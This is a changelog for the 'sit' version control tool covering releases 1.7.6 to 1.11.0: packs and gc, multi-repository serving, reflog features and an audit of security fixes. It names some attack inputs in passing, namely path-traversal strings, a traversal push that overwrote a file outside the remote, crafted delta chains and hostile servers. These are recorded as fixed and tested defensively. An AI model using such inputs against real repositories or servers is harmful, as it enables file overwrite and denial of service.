- Every directory on the way must be a real directory, not a symlink, and the last must hold `.sit/HEAD`. Anything else is a 404, the same answer whether something is there or not.
- Each repository's store handle, lock and identity is kept between its requests, for up to 64 repositories; past that the least recently used is closed. A repository removed while kept answers 404.
- `--repos` and `--stdio` are exclusive (an `ssh://` URL names its repository by path). `--repos` needs a directory. The banner says what is served.

### Added — base-path URLs

- `http://` and `https://` remotes may carry a path: `http://host:port/team/beta`. Every request goes to that path followed by `/sit/v1/…`, with trailing `/` dropped. An empty, `.` or `..` segment is refused. Until now any path was "not supported".
- `sit clone` names the checkout after the URL's last path segment, as git does: `sit clone http://127.0.0.1:8484/team/beta` → `./beta`.
- A 404 on the refs list now says "the server has no sit repository at that URL (404)" rather than "returned non-200".

### Changed — gc on a served repository (store sessions)

- `sit serve` held a repository's store lock from its first request until it exited, so `sit gc` refused on a served repository. Each request is now a store session: the lock is taken for the request and given back when the response is sent.
- On entry the store file's device and inode are compared with the ones the open handle has. A difference means a gc replaced the file, so the handle, the pack lists and the mappings of packs that are gone are dropped, and the request reads what gc left.
- The read API (`sit_diff_path`, `sit_repo_status`) does the same per call, so gc runs while owl or thoth have the repository open.
- Commands are unchanged: one process holds the lock until it exits. [Architecture 008](docs/architecture/008-gc-runs-alone.md).

### Fixed — per-repository caches (R6)

- **A second repository opened in one process was read through the first one's store and index.** `sit_repo_open` now drops the previous repository's store and index handles, store lock and pack lists. Two `.sit` repositories opened in turn reported the second one's clean files as new, with "HEAD's tree cannot be read".
- **Pack mappings are keyed by resolved path, not repo-relative.** Two `.git` repositories with different packs of the same name (git names a pack by its object list) read each other's bytes.
- Mappings of pack files that no longer exist are unmapped at the next store session, and their delta-base-cache entries dropped. A later mapping can reuse the address.

### Security

- `--repos` names are judged lexically before anything touches the filesystem, then resolved with `lstat` on every directory, so no symlink leads out of `<dir>`.
- The integration suite sends traversal spelled every way the client would not send it (`/../`, `/team/../alpha/`, `%2e%2e`, `%2f`, `//`, a symlink) and requires a 404 for each.
- A new fuzz target checks both path validators against independent readings and requires that random paths route nowhere under a directory that does not exist.
- Per-request path joins are on the stack: the serve heap test caught 40 B per request from the first cut.

### Performance

Server CPU per request from `/proc`, minimum of 6 alternating runs of 4,000 requests, against the packed 1,600-commit fixture. Host load was ~25, so ±10 µs is noise:

| | 1.10.1 | 1.11.0 |
|---|---:|---:|
| `GET /sit/v1/refs` | 125–127 µs | 130–132 µs (≈ +5 µs: the lock, unlock and `stat`) |
| `GET /sit/v1/objects/<HEAD>` | 430–475 µs | 467–485 µs (within noise; with sessions disabled the same build measured 470 against 467) |

### Docs

- [ADR 0017](docs/adr/0017-serving-many-repositories.md) records the routing decision and the alternatives.
- [Architecture 008](docs/architecture/008-gc-runs-alone.md) describes store sessions.
- ADR 0016 is amended (gc on a served repository), and ADR 0009 is amended (what `sit_repo_open` drops, and the per-call lock).
- CLAUDE.md: a rule that per-repository state is keyed by root or reset on a repository switch, and the store-lock rule now covers sessions.
- The getting-started guide documents `--repos`, base-path URLs and gc on a served repository.
- **Roadmap.** The 1.11.0 slot is done, and the next minor is 1.12.0 (`.git/` CLI parity). New unscheduled item: send the real `Host:` header, for a name-routing proxy in front of `--repos`.

### Tests

- **Unit, 616 → 650:** `test_1110_serving` covers the name and base-path rules, `wire_http_open`'s base path and request paths, a store state saved and loaded across a switch, and the base cache dropping only a forgotten mapping's entries.
- **Integration, 574 → 600:**
  - Section 41a clones nested and plain names, checks the derived directory and the plain 404 message, and checks that unknown names, a missing `.sit`, a symlink and a dot-name are refused. It sends eight raw traversal requests, pushes into one repository and not another, and checks that `--repos` refuses a file and `--stdio`.
  - 41b runs gc on a served repository, then pulls, gc's again and clones.
  - 41c, through the shipped read bundle (`repo_switch_probe.cyr`), opens two `.sit` repositories in turn, runs gc between two API calls, and reads two `.git` repositories with same-named packs.
  - 39f now asserts gc while `sit serve` is idle.
- **Fuzz, 22 → 23 targets:** `fuzz_serve_repo_paths` (200,000 rounds).

## [1.10.1] — 2026-10-20 — a clone from a relative path records an absolute origin

### Fixed

- **`sit clone ../src dst` left a clone that could not fetch, pull or push.** Clone stored `remote.origin.url` exactly as typed. A relative path is relative to the directory clone ran in, but every later command runs at the clone's root (sit does not search upward, ADR 0003). From there `../src` named another directory, and `fetch` / `pull` / `push origin` failed with "cannot open remote object db". Every release through 1.10.0 did this. Clone now records the absolute path, as git does (`_clone_origin_url`, `src/wire.cyr`):
  - Leading `.` and `..` segments are applied to the working directory. getcwd returns it free of symlinks, so that is exact.
  - From the first other segment on, the path is kept as typed. A `link/..` means the parent of wherever `link` points, which no lexical rule can know.
  - Trailing slashes are dropped, and `file://` keeps its scheme.
  - An absolute path, or any network URL, is recorded unchanged.
  - The clone itself reads from the path as before. A remote added with `sit remote add` is unchanged: it is typed at the repository's root, so a relative path there already means what it says.

### Tests

- **Integration, 561 → 574:** section 40 clones by `../src`, `../src/`, `./.././src`, `file://../src`, from two levels down, by `./src` and by an absolute path, checks the recorded origin for each, then fetches, pulls and pushes from inside the clone. On the 1.10.0 source, 11 of its 13 assertions fail.
- Section 39's push into a packed repository went through a remote added by absolute path to avoid this bug; it is left as it is, as a test of `remote add`.

## [1.10.0] — 2026-10-20 — storage: packs and `sit gc`

The 1.10.0 minor. Reachable history moves into git-format packs written by the new `sit gc`. The 1,600-commit benchmark history goes from **62.8 MiB to 875 KiB**, smaller than git's own store for the same history in the same object format. The patra schema is unchanged, the wire format is unchanged, and the toolchain stays at cyrius 6.7.15. Decision record: [ADR 0016](docs/adr/0016-packs-for-storage.md).

### Added — `sit gc`

- **Packs every reachable object.** That covers refs, the stash, HEAD, every reflog entry and the staged index. Everything goes into one pack, `.sit/packs/pack-<id>.pack` with its `.idx`, in **git's SHA-256 pack v2 / idx v2 format**. `git index-pack --object-format=sha256` rebuilds sit's `.idx` byte for byte, and `git verify-pack` and `git fsck --full` accept the pack. The integration suite asserts the first two whenever git is present.
- **Skip-deltas**, as Subversion stores them. Counting the versions at a path newest first, version *k* is a delta against version `k & (k-1)` when that is under half its size, else against the adjacent version, else whole. A chain is at most popcount(*k*) links, so the newest version, the one a checkout reads, is whole and an old one is a few deltas away. In the fixture the deepest chain is 10 and one tree of 1,600 is whole. Linear chains (each version against the next, depth 50), the first cut, kept 33 whole trees, 62% of the pack.
- **Then it compacts.** `.sit/objects.patra` is rewritten without the packed objects, keeping as rows what nothing reaches. Objects of older packs that are no longer reachable are written back as rows ("loosened", git's `repack -A`), so `fsck --prune` can judge them by its grace window. Superseded packs are removed.
- **Checked before and after.** Every object is hashed against its id as it is read. The new pack and index are read back through the reader every command uses before they are named, each object reconstructed and hashed. Every row of the new store is verified going in and again from the file. On any mismatch gc changes nothing (`run sit fsck`). A crash leaves duplicates, never a gap.
- **Runs alone.** It refuses while another sit process has the store open (`sit serve`, a command still running). See the store lock below.
- `sit gc` takes no arguments, and refuses in a `.git/` repository (`use git gc`) and on a symlinked `.sit/packs`.

### Added — reading packs

- `read_object` reads packs first once a repository has any, then rows. `resolve_hash` finds short ids in packs too. `write_typed_object`, `db_object_has` and `db_object_insert_raw` count a packed object as present, so no command, fetch or push adds a row that duplicates one.
- sit packs are self-contained: the reader refuses a REF_DELTA in one (`_pack_obj_ex(…, allow_ref = 0)`). It now also reports the object's type, which sit frames like a stored row.
- **A delta base cache** in the pack reader (32 MiB, keyed by pack mapping and offset) serves git mode too. A chain read in order (gc's verification, fsck, a clone of a packed repository) costs one delta per object instead of the whole chain. Reading the end of a 50-delta chain over 32 KiB costs 2.08 ms cold and 25 µs warm. Without it, gc's read-back of the fixture's first pack took 3.7 s; with it, 0.43 s. The 1.12.0 slot's "delta base cache, if walks need it" is this.

### Added — the store lock

gc renames a new `objects.patra` over the old one. A process that opened the old file would go on writing into a file nothing reads. So every process that opens a store now first takes `.sit/objects.flock` shared and holds it until it exits; that covers `get_object_db` and a file:// remote's `remote_objects_open`. gc takes the lock exclusive or refuses, and a command started during a gc waits ("waiting for `sit gc` to finish with the object store"). The file is created `O_CREAT|O_EXCL` and opened read-only with `O_CLOEXEC`. Where it cannot be created (a read-only repository) the store opens unlocked, and gc cannot run there either. [Architecture 008](docs/architecture/008-gc-runs-alone.md).

### Changed

- **`fsck`** checks rows and packs apart, each through its own reader, so a row duplicating a packed object is checked too. It also checks every pack's and index's trailing SHA-256 and that the index names its pack (`bad pack <path>`, counted as bad, so `--prune` refuses).
- **`fsck --prune` deletes rows only.** A packed dangling object is reported (`kept N packed (the next `sit gc` loosens them)`). Delta bases need no fsck edge, because a pack is self-contained and never pruned in part. Tested with `.sit/logs` deleted (CLAUDE.md rule).
- **Transfer.** A packed object has no stored bytes of its own, so `db_object_read_raw` / `db_object_read_both` reconstruct it and compress it at level 1 as it leaves the store. Every clone, fetch, push and `sit serve` read goes through them. The receiving side is unchanged: it verifies every object against its id and stores the bytes as they came. The CLAUDE.md transfer rule says so.
- **`delta_generate`** returns freelist memory, the caller's to free (it was bump-allocated, and gc makes thousands). It extends each match backwards over the pending literal, as git's `create_delta` does: a tree with one entry removed was a 61-byte delta and is now 15. It also sizes its hash table to the base, 256 to 16,384 buckets: a 100-entry tree's delta took 101 µs, now 22 µs. It still round-trips through the read side's interpreter in the differential test.

### Security

This release's security pass covered the new input and write paths:
- **A file:// remote's packs are hostile input.** They are read through the hardened pack reader (S-24, D3–D6 and R3–R5 bounds). A REF_DELTA is refused in a sit pack, so a hostile pack cannot reach into `.git/`. `_sit_idx_open` checks the count against the file size before any table address is used, and the prefix scan bounds its fanout range by that count. Every object leaving a pack is verified against its id by the receiver, as before. The delta base cache is keyed by pack mapping, so one store's pack never answers for another's.
- **gc's writes** go through `O_CREAT|O_EXCL` behind a parent-symlink check (`_gc_create`), and a symlinked `.sit/packs` is refused. The lock file is created `O_EXCL` and only ever flocked. Compaction refuses to rename over a store that has a write-ahead log beside it.
- **Buffers.** Every new stack buffer is checked against its largest write (`_gc_ofs_enc`'s 16 bytes for a 10-byte encoding; the 512- and 4,352-byte key and path buffers fall back to the heap past their size; `getcwd` gets its buffer's size).

### Compatibility

A repository you have run `sit gc` in needs **sit ≥ 1.10.0** to read its history. Older builds do not know `.sit/packs/` and find the packed objects missing, and they fail closed: their `fsck` reports `missing` and refuses `--prune`. This includes consumers built against an older `dist/sit-read.cyr` (owl, thoth), which need this release's bundle. Nothing changes on disk until someone runs gc, and a store written by 1.9.0 needs no migration.

### Performance

All on the benchmark fixture (`scripts/benchmark.sh`'s history, 1,600 commits, one file added per commit), DCE builds:

| | 1.9.0 | 1.10.0 after `sit gc` |
|---|---:|---:|
| object store | 62.8 MiB | **875 KiB** (pack 683 KB, idx 193 KB, rows 20 KB) |
| git, same history, `--object-format=sha256`, `git gc` | | 1.03 MB (pack 819 KB, idx 193 KB, rev 19 KB) |
| `log --oneline` | 116.2 ms | 61.8 ms (−47%) |
| `fsck` | 7,106 ms | 2,018 ms (−72%) |
| `status` / `show --stat` (oldest) | 31.7 / 4.4 ms | 31.3 / 4.2 ms |
| `clone` (file://) of it | 5,789 ms | 6,955 ms (+20%: packed objects are compressed on the way out; 43% at level 6) |

`sit gc` itself takes 5.3 s the first time on the fixture, 2.8 s of it reading 63 MB of rows out of patra, and 2.6 s on a repeat. git takes 0.6 s; that cost is the roadmap's "gc's remaining costs". On repositories that have not been gc'd, nothing moves: CPU minimum of 7 alternating runs, 1.9.0 → 1.10.0, add ×100 +1.0%, commit −1.9%, status +0.5%, log (300 commits) +1.1%, checkout −0.3%, clone +1.8%, fsck −1.6%.

### Docs

- [ADR 0016](docs/adr/0016-packs-for-storage.md) records the storage decision. It replaces the roadmap's plan, a delta-base column in `objects`: patra keeps each BYTES value in at least one 4 KiB page, so delta rows alone would have floored the fixture near 21 MB.
- [Architecture 008](docs/architecture/008-gc-runs-alone.md) covers the store lock, what it costs, and its gaps (gc on a served repository is a 1.11.0 item).
- CLAUDE.md gains a rule: only gc replaces the store or removes a pack, under the exclusive lock, and every store open takes it shared. The transfer rule covers packed objects. The bundle step now points at `cyrius.cyml`'s module lists instead of a hand list that had gone stale.
- The getting-started guide documents `sit gc` and the pack-aware `fsck`.
- **Roadmap.** The 1.10.0 slot is done. Its ride-along, index paths over 255 bytes, moves to unscheduled with the reason (no schema change to ride with). New entries: gc on a served repository (1.11.0), packs on the wire, gc's remaining costs (unscheduled).

### Tests

- **Unit, 591 → 616:** `test_1100_packs` covers entry headers and OFS distances round-tripping through the reader's decoders at every encoding boundary, the pack-name filter, an in-memory pack read cold and then from the cache (with ownership of the copy), the base itself served from the cache, REF_DELTA refused in a sit pack, and the cache staying under its limit.
- **Integration, 506 → 561:** section 39 covers gc against every reader's view of history, tag, stash and index; a repeat gc producing the same pack; new commits making a new pack; loosening, then `--prune-now` with `.sit/logs` deleted; clone (file, relative path, http) from a packed repository; push into one copying only what it lacks; gc refusing under a running `sit serve` and under any shared lock; a command waiting under gc's lock; a damaged pack (`bad pack`, `--prune` and gc refusing, nothing changed); a symlinked `.sit/packs`; git rebuilding the same `.idx` and verifying the pack; and the read bundle's API on a packed repository.
- **Fuzz, 21 → 22 targets:** `fuzz_pack_codec` round-trips 500,000 random entry headers and distances. `fuzz_pack_obj` also reads every mutated chain through the sit-pack path twice (the second from the cache) and requires the same answer.
- **Benchmarks:** `delta-tree-100` / `-2000` and `pack-chain-10` / `-50`, cold and warm.

## [1.9.0] — 2026-10-19 — the top-level CLI through cmdit: `--help`, `--version`, shell completions

The 1.9.0 minor. sit's command dispatch moves onto cmdit, the AGNOS argument-parsing distlib ([ADR 0015](docs/adr/0015-cli-dispatch-through-cmdit.md)). What every command does with its arguments is unchanged; the toolchain stays at cyrius 6.7.15.

### Added

- **`sit --help` / `sit -h`** prints the command table on **stdout** and exits 0, including `sit --help <command>`. Until now `--help` was an unknown command.
- **`sit --version` / `sit -V`** prints `sit <version>` (from `sit_version_string()`, generated from `VERSION`). CI now checks it matches `VERSION`.
- **`sit completions <bash|zsh|fish>`** prints a completion script for sit's commands, with their descriptions where the shell shows them. Install: `sit completions bash > ~/.local/share/bash-completion/completions/sit`, `sit completions zsh > ~/.zfunc/_sit`, `sit completions fish > ~/.config/fish/completions/sit.fish`. The scripts complete command names, then files. Per-command flags arrive with per-command parsing, which stays optional on the roadmap.

### Changed — dispatch through cmdit, everything after the command unchanged

- `src/main.cyr` registers one cmdit verb per command, with `print_usage`'s descriptions, and calls `cmdit_dispatch`. A matched command runs the same `cmd_*()` as before, which still reads the rest of argv itself. cmdit hands every token after the command that is not one of its own flags to the command, and sit has no global flags, so `sit status --version` or `sit commit --help` reach the command as they did.
- Usage errors keep their text and exit code: an unknown command, an unknown option before the command (`sit -x status`) and a `--` before the command all print `sit: unknown command` and the table to stderr, exit 1; no arguments prints the table to stderr, exit 1. cmdit's own error text and exit code 2 are not used. The `--` case is a guard: cmdit consumes a pre-command `--`, which would shift every `argv(n)` a handler reads.
- The usage table gains the `completions` row and an `options:` section for `-h` / `-V`.

### Dependencies

- **cmdit 1.4.0**, sit's one git dependency (`[deps.cmdit]`, pinned by tag). It is called only from `src/main.cyr`, which neither `[lib]` profile lists, so `dist/sit.cyr` and `dist/sit-read.cyr` contain none of it. A new CLAUDE.md rule keeps it that way.
- `cyrius distlib` now attributes the stdlib leaves cmdit brings (`args`, `alloc`, `string`, `io`, with `vec` / `result`) to cmdit, so the bundles' requires block and `.deps` sidecars no longer list them (`dist/sit.deps` 20 → 14 leaves, `dist/sit-read.deps` 16 → 11). The bundles' consumers compile them against their own stdlib lists: owl (cyrius 6.6.2) builds unchanged and passes its 7 tests, and thoth (6.6.6) builds. A consumer relying on the requires block alone would add those leaves to its `[deps] stdlib`.

### Performance

cmdit costs about 0.05–0.08 ms per invocation, for registering 36 verbs and one dispatch pass. DCE builds, CPU time, minimum of 200 alternating runs: `sit status` 1.178 → 1.262 ms, `sit cat-file HEAD` 0.749 → 0.803 ms.

### Docs

- ADR 0015 records the decision and its boundary (cmdit in `main.cyr` only; per-command parsing not part of it).
- The roadmap's 1.9.0 slot is done. Its optional second step (each command on its own cmdit handle) moves to unscheduled with its notes, and the next minor is 1.10.0, storage.
- CI's and the release workflow's "resolve deps" comments described `cyrius deps` as a no-op guard with zero git deps; they now say it resolves cmdit.

### Tests

- **Integration, 479 → 506:** section 38 — `--help` / `-h` on stdout with exit 0 (and `--help <command>`), `--version` / `-V` against `VERSION`, the usage-error cases and their exit code, flags after a command reaching it, every shell's completion script (parsed by `bash -n`, and by `zsh -n` / `fish -n` where installed), and a drift check that the usage table and the completion verbs list the same 36 commands.
- Unit (591) and fuzz (21 targets) are unchanged; they do not touch CLI parsing.

## [1.8.0] — 2026-10-19 — history ergonomics: `merge -m`, a three-way `stash pop`, reflog expiry and `@{<date>}`

The 1.8.0 minor: new behaviour on existing commands. No new command, no storage or wire change; the toolchain stays at cyrius 6.7.15.

### Added — `sit merge -m <msg>`

`-m` was accepted and ignored since the command existed: every merge commit read "Merge branch '<x>'", and CI had passed `-m` since v0.5.x without noticing. It now sets the message.
- **Anywhere on the line, for an octopus too.** `merge` parses its arguments once: `-S` and `-m <msg>` may come before, between or after the branches. Before, any flag sent the command down the single-branch path, so an octopus could be neither named nor signed; `sit merge o1 -S o2 -m "Octo"` now writes a signed three-parent commit.
- **Across a conflict stop.** The message waits in `.sit/MERGE_MSG`, and a bare `sit commit` that resolves the merge takes it (git's MERGE_MSG). `merge --abort`, `reset --hard` and the resolving commit clear it. A `MERGE_MSG` with no merge in progress is never read.
- Without `-m` the default messages are unchanged. `-m` with no message, and any other option, are refused.

### Changed — `sit stash pop` onto a moved HEAD applies the stash three-way

Since 1.6.4 (A5) pop refused once HEAD had moved past the commit the stash was made on, because restoring the snapshot wholesale rolled every later commit back. It now does what git does: it applies the stash's *change* — the commit it was made on → the snapshot — onto HEAD, without committing and without moving HEAD.
- **Clean:** the worktree and index take the merged result (edits, files the stash added, files it deleted), and the entry is popped.
- **Conflict:** markers are written through the same path merge and cherry-pick use, CONFLICTS is recorded (so `sit commit` refuses until they're resolved), and the entry is **kept**: resolve, `sit add`, `sit stash drop`.
- **Refusals keep the entry and write nothing:** a dirty tree, an untracked file in the way, an unreadable tree.
- Pop at the base commit is unchanged. The materializer gained an entry-level form (`materialize_entries_safe`), so the merged tree lands without a throwaway commit.

### Added — `sit reflog expire`, `sit reflog delete`, and `<ref>@{<time>}`

Reflogs never expired, so the objects they protected stayed until the logs were cleared by hand.
- **`sit reflog expire [--expire=<when>] (--all | <ref>...)`** drops entries made at or before `<when>`: 90 days ago by default (git's gc.reflogExpire), `now` for all, `never` for none. **`sit reflog delete <ref>@{N}`** removes one entry. Both rewrite the log under the lock reflog appends take, through a lock file and rename, so a crash leaves the old log or the new one. `sit reflog show [<ref>]` is the listing's git name; a bare `sit reflog` still lists.
- **`<ref>@{<time>}`** names the value a ref had then, anywhere a revision is accepted: `HEAD@{yesterday}`, `main@{2 days ago}` / `main@{2.weeks.ago}`, `main@{2026-10-01}`, `main@{2026-10-01 14:30[:00]}`. All times are UTC: sit writes every timestamp as `+0000` and has no time-zone database (git reads an unzoned date as local time; on a UTC host they agree). Before the log begins it falls back to the oldest value known, with a warning, as git does.

### Changed — `fsck --prune` dates trees and blobs by the commits that reach them

Under its 90-day window `--prune` could date only commits, so it kept every dangling tree and blob: after a discarded commit aged out it was pruned, and everything it held stayed dangling for ever. Now a dangling tree or blob reachable only from dangling commits past the window goes with them; one a dangling commit inside the window reaches is kept; one no dangling commit reaches (a blob staged and abandoned) is still undatable and kept. On a planted two-year-old discarded commit, 1.7.6's `--prune` removed 1 object and left 2 dangling; 1.8.0's removes all 3 and keeps the blob it shares with live history. `--prune-now` is unchanged.

### Docs

- The roadmap is forward-only: the current-state paragraph and the closed 1.7.x section are gone, and the upstream asks say which are on the other repo's roadmap. cmdit CLI parsing moves up to **1.9.0**, and storage (1.10.0), serving many repos (1.11.0) and `.git/` CLI parity (1.12.0) each move back one.
- The 1.7.6 entry and audit report listed "a word-wise `memcpy`" as a sankoch ask; it was neither sankoch's nor needed, since sit's own delta copy does it (`_pack_copy`). Removed, and both now say which asks are filed where.

### Performance

No path got slower. DCE builds, each child's CPU time, minimum of 11 alternating runs against 1.7.6 (the host was saturated, load ~33 on 16 cores): `add` ×100 −1.0%, `commit` −2.8%, `status` −1.2%, `log --oneline` +3.3%, `checkout` there and back +1.8%, `clone` +0.6%, `fsck` −1.3% — all inside the noise of that load.

### Tests

- **Unit, 566 → 591:** `test_180_reflog_time` — the calendar arithmetic, every time form (and refused ones: a day the month lacks, a leap day in a common year, an unknown unit, trailing words), a log line's timestamp, and the date selector's parse.
- **Integration, 424 → 479.** Section 35 (`merge -m`: before and after the branch, an octopus with `-S` and `-m`, MERGE_MSG through a conflict, cleared by abort and `reset --hard`, refusals, the default message), 36 (three-way pop: clean, conflict, dirty tree, untracked file in the way), 37 (`@{<time>}` against planted timestamps, `expire`, `delete`, `show`, and `--prune` taking a planted old commit with its tree and unique blob but not a blob a recent dangling commit shares). Section 18e now checks that `-m` names the merge, and 1.6.4's A5 case expects the apply instead of the refusal.
- **Fuzz, 20 → 21 targets:** `fuzz_reflog_time` (300k inputs mixing time-spec words with random bytes through `reflog_time_parse` and the selector parse), and `fuzz_reflog_index` now drives the line-timestamp and at-time readers too.

## [1.7.6] — 2026-10-19 — closing 1.7.x: fetched objects are verified, and a P(-1) audit of everything since 1.6.4

The last 1.7.x patch: a full P(-1) hardening and closeout pass over 1.7.0 → 1.7.5. Four reviews (network, local writes, the untrusted read path, external advisories) and a re-read of the fixes found 45 issues, each reproduced against 1.7.5 and red/green-tested:
- **4 HIGH:** all fixed.
- **22 MEDIUM:** 20 fixed, 2 deferred to the minors whose surface they need.
- **19 LOW:** all fixed.

No CRITICAL. An independent review of the finished diff then found five regressions in the first cut of the fixes (a chain budget that refused real repacks, a rebase loop, a config file's mode reset, `sit show`, a symlink in the ownership test); all fixed before release. The full report is [`docs/audit/2026-10-19-1.7.6-audit.md`](docs/audit/2026-10-19-1.7.6-audit.md). The toolchain stays at cyrius 6.7.15, and there is no new surface.

### Security — fetch and clone stored whatever the server sent (HIGH, N1)

`copy_objects` stored each object under the id the server named without hashing it; ADR 0006 and CLAUDE.md said not to re-hash on the transfer path and left that to `fsck`. A hostile server, or a proxy in front of an honest one, could answer a blob id with other bytes: 1.7.5 cloned it (rc 0), checked it out, and `verify-commit` still said "good", since the signature covers the tree id, not the stored bytes. Now every object sit stores from elsewhere is inflated, its framing type checked against the type it was sent as, and its SHA-256 compared with its id, **before** it lands and before any ref moves. Commits and trees are verified where the walk reads them (it inflates them anyway), blobs in `copy_objects`; `sit serve` checks pushed objects with the same `_object_verify`. Nothing is recompressed: what is stored is the compressed bytes received. ADR 0006 is amended, and the CLAUDE.md rule now reads *verify everything stored from elsewhere; never recompress*.

Cost, by CPU time against 1.7.5: on a 100-commit file:// clone, 77.4 ms → 87.6 ms (minimum of 21 alternating runs), of which verification is 6.6 ms — the same build with it short-circuited takes 81.0 ms. On blob-heavy content it is one SHA-256 pass over the received bytes: 500 compressible 21 KB blobs (10.5 MB) clone in 0.63 s against 0.44 s.

### Security — `sit serve`

- **Pushes of objects over ~64 KiB failed over every network transport (N2).** sandhi's default 64 KiB request buffer. All three loops (plain, `--tls`, `--stdio`) now take requests up to 16 MiB + 64 KiB, the object ceiling plus headers.
- **The fast-forward check had no work bound (N4).** The walk now carries the 60 s request deadline the TLS loop already applies, and a push past it is answered 503.
- **The `--tls` loop skipped sandhi's request-framing checks (N5).** It answers 413 / 400 / 501 like the plain loop, and closes after one request when bytes are pipelined behind it.
- **A pushed ref must name a commit (heads) or a commit / tag object (tags)**, and a pushed commit whose headers no reader accepts is refused (R12, below).
- **An unreadable ref file read as absent (K2):** the push then created it over the old tip with no fast-forward check, and a FIFO there blocked the server. Existence is `lstat`'s answer now; anything but a regular file is a 500.

### Security — trust and credentials

- **The TOFU pin store was rewritten in place, and a failed write ignored (N3).** A full disk or an interrupted write left an empty `~/.sit/known_certs`, and the next connection pinned whatever certificate it was shown. Pins are now recorded under a lock file, re-read under the lock (a racing writer's pin is seen), and renamed into place; a pin file that exists but cannot be read refuses the connection.
- **A repo-local `.sit/config` could send any 0600 one-line file as the bearer token (X5)**, to a URL of its choosing, or turn certificate checking off. `remote.<name>.tokenFile` and `http.sslVerify` / `caBundle` / `sslCert` / `sslKey` count from `.sit/config` only when the effective user owns `.sit/` and the config itself, by `lstat` so a planted symlink does not borrow a file's owner (git's safe.directory test); otherwise `~/.sitconfig` decides, with a warning.
- **file:// push validated neither the branch nor the remote ref (L11 / X1 / X3).** `sit push origin ../../victim/notes.txt` overwrote a file outside the remote, and a symlinked remote ref was read as "no tip" and then written through. The branch is checked with `refname_valid`, the remote ref is written root-anchored and atomically (`sf_write_atomic_at`), and a symlinked or unreadable remote ref is refused.

### Fixed — data loss in ordinary commands

Every one of these exited 0 on 1.7.5.
- **Octopus merge overwrote uncommitted edits (HIGH, L1)**, an A1 regression: it never checked the tree, then told the materializer it had.
- **`reset --hard` kept MERGE_HEAD (HIGH, L2)**, so the next commit, on any branch, recorded the abandoned merge. It clears MERGE_HEAD, CHERRY_PICK_HEAD and REVERT_HEAD, as git does, and `checkout` refuses while any of them exists.
- **A conflicted merge wrote over an untracked file at a conflict path (L3)**, and wrote the worktree before recording the conflict (L20). Refused before anything is written; the record comes first.
- **`sit rm` deleted a file with unstaged edits (L4).** Refused unless `--cached`.
- **Ref writes were not atomic, and a ref that was not a commit id read as "unborn" (L5, N6).** A crash between truncate and write left an empty `refs/heads/main`; the next commit started a new root over the branch. Every ref and state file now goes through `sf_write_atomic` (`<path>.lock` with `O_EXCL`, fsync, rename; the replacement keeps the old file's permission bits), and `commit` / `pull` refuse a branch whose ref is broken.
- **`stash` discarded a file HEAD tracks but the index does not (L6)**, after `sit rm --cached`. Refused while such a file differs from HEAD.
- **`rebase --continue` after a non-conflict stop dropped the step's change (L7)**: an untracked file in the way stopped the rebase, and `--continue` committed the previous tree under the step's message. A stop that left no conflict and no change re-applies the step; one whose tree landed but whose ref write failed is committed; a resolution equal to HEAD's tree is skipped, not committed empty.
- **A missing subtree read as an empty directory (L8).** `flatten_tree` dropped a subtree's failure, so checkout, reset and merge to a commit with a missing `d/` tree deleted `d/`, rewrote the index and reported "clean". The failure now propagates; merge, cherry-pick, revert, octopus, `diff <a> <b>` and `show` refuse an unreadable tree instead of treating it as empty.
- **A clean three-way merge could move a line (L9).** An insert at the *end* of the other side's change was called disjoint (1.6.4 fixed the start), so with repeated lines (`}`, blank lines) it could land on the wrong side of a removed line: base `if x } } end`, ours adds `y` after the first brace, theirs drops a brace → "clean" `if x y } end`. It conflicts now, as in git. Differential against `git merge-file`, 400 random cases: 78 clean merges byte-identical, 0 differing. The 32 cases sit merges and git conflicts on are all edits to adjacent, distinct base lines, which sit applies both of.
- **Re-running `sit init` moved HEAD to main (L10)** with no reflog entry. HEAD is written only by a fresh init.
- **An index write patra failed to land was reported as success (L12).** `sit add` printed "added" with nothing staged. `index_upsert` and the new `index_rename_path` each run in one transaction, which patra reports honestly; the autocommit gap is an upstream ask.
- **`sit mv` missed `add`'s 255-byte check and left a staged deletion (L13).** Checked before the rename; the index moves in one transaction or the file is moved back.
- **`config` set on an unreadable config replaced the file (L15).**
- **`commit` cleared MERGE_HEAD before moving the ref (L19)**, so a failed ref write lost the merge parent; and a failed ref write at **`rebase` start** left the worktree on upstream (L21).

### Fixed — the read path (git read mode and the public API, in owl and thoth)

- **`sit_repo_status` / `sit_diff_path` kept every blob and worktree file they compared (HIGH, R1).** Both are freed after the compare, `packed-refs` and a detached `.git/HEAD` are read into freelist buffers freed after the lookup, and the per-call `tree_find` map is released. 200 files × 50 KB, 10 calls:

  | | 1.7.5 | 1.7.6 |
  |---|---:|---:|
  | `sit_repo_status`, kept per call | 10,095,656 B | 93,968 B |
  | resident growth over 10 status calls | 202,384 KB | 80 KB |
  | `sit_diff_path` on an unchanged file, kept per call | 110,739 B | 59,752 B |

  What is left is the flattened tree, the worktree listing and the result records; an arena per API call (roadmap) would close it.
- **`sit_diff_path` diffed unchanged files (R9)**, against its contract — about 160 B per line, so an unchanged 16 MiB file of newlines cost 2.6 GB. It returns 0.
- **Every .sit-mode blob compressing past 4:1 took a fresh 16 MiB buffer per read (R10)**, on the bump heap at most sites. One inflate, `obj_inflate_fl`, replaces seven copies of the sizing and sizes the retry from the object's own header. 500 compressible blobs: `fsck` peak RSS 2,137 MB → 30 MB, `clone` 1,071 MB → 18 MB.
- **Crafted delta chains cost minutes of CPU (R4).** One read may produce at most 4 GiB across its chain — git's `--depth=250` at sit's 16 MiB object ceiling — delta copies go eight bytes at a time, and the pack that answered last is asked first, so a REF chain does not re-list the pack directory per link. A 4095-step chain of 16 MB results (a 114 KB pack): 244 s of CPU on 1.7.5, refused in 1.1 s now — the one kind of object 1.7.6 reads less of, since producing it takes 64 GiB of work. A legitimate 40-step chain reads byte-identical, 5.4× faster (0.46 s of CPU against 2.48 s), and a 12 MB file with 160 revisions repacked `--depth=250` (chains to 157) reads all 161 versions byte-identical to git — the first cut of the budget, 1 GiB, refused 76 of them, which the closeout review caught. A REF cycle beside 1,000 packs: 12.9 s → 0.04 s.
- **An empty object in a pack could not be read (R3)** — every empty file (`__init__.py`, `.gitkeep`) in a gc'd repo. A 0-byte inflate is valid; the result must equal the declared size, as git requires.
- **A REF_DELTA with a loose base kept that base on every read (R5)**; **a refused Myers diff kept ~73 MB (R8)**; **an unopenable `.idx` kept ~320 B per read (R14).**
- **Reading a reflog was quadratic (R7).** One pass: `fsck` or `sit reflog` over 5,000 entries 10.8 s → 0.02 s of CPU; 20,000 entries now take 0.06 s.
